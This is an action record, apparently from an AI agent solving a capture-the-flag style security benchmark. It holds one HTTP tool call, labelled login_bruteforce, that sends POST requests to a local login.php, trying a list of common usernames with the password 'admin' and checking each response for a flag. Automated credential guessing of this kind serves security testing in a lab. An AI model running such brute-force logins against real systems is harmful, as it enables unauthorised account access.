# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"form":{"password":"admin","username":"{{params(u)}}"},"fuzztag":true,"keyword":"flag","max-requests":20,"method":"POST","url":"http://127.0.0.1:32882/login.php","variables":{"u":["admin","admin","administrator","root","user","test","guest","info@xbow.com","xbow","XBOW","admin@xbow.com","contact","support","ceo","cto","john","alice","bob","dev","operator"]}},"identifier":"login_bruteforce"}
```

